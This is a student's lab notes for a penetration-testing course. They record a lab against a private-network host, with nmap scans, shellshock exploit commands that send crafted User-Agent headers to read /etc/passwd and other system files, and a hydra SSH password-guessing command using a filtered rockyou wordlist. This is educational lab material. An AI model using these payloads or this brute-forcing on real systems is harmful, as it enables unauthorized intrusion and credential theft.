Benjamin Dalton
SEC-335
Spring 2022

### Notes:
* nmap OS detection is too unclear to be used as a single source for OS information, suplement with research on the RPM
* The shellshock vulnerability commands:
> sudo nmap -sV -p 80 --script http-shellshock --script-args uri-/cgi-bin/status,cmd"echo ; echo ; usr/bin/whoami" 10.0.5.23  
> curl -H "User-Agent: () { :; }; echo ; /bin/cat /etc/redhat-release" bash -s :'' http://10.0.5.23/cgi-bin/status  
> curl -H "User-Agent: () { :; }; echo /bin/cat /etc/passwd" bash -s :'' http://10.0.5.23/cgi-bin/status  
> curl -H "User-Agent: () { :; }; echo /bin/cat /sbin/ifconfig" bash -s :'' http://10.0.5.23/cgi-bin/status  
* Hydra was another program used during this Lab, a password testing tool for running multiple passwords against a device  
> sudo hydra -l <User> -p <Password list> 10.0.5.23 -t 4 ssh  
* Video for collecting root-flag.txt: https://drive.google.com/file/d/1rL563a9SiLq6sJI33svS3hU2GoTGaoh4/view?usp=sharing  
* Zcat was another tool used during this lab, and is mainly used to generate a number of passwords to guess a password
> In the lab, the command ran was:  
> sudo zcat /usr/share/wordlists/rockyou.txt.gz | grep -i samwise > /home/champuser/Desktop/List.txt  

### Reflection

This lab was one of the heftier labs that was completed this semester, especially in regards to the shellshock vulnerability and the level of involvement on the part of the investigator.  Frankly, I am lucky that more than myself were looking for the exact version of CentOS since the OS detection used to figure out the general range of release was too constrictive.  While having this much access to a website is not common, I think that these commands are going to serve me well as I learn and perform more.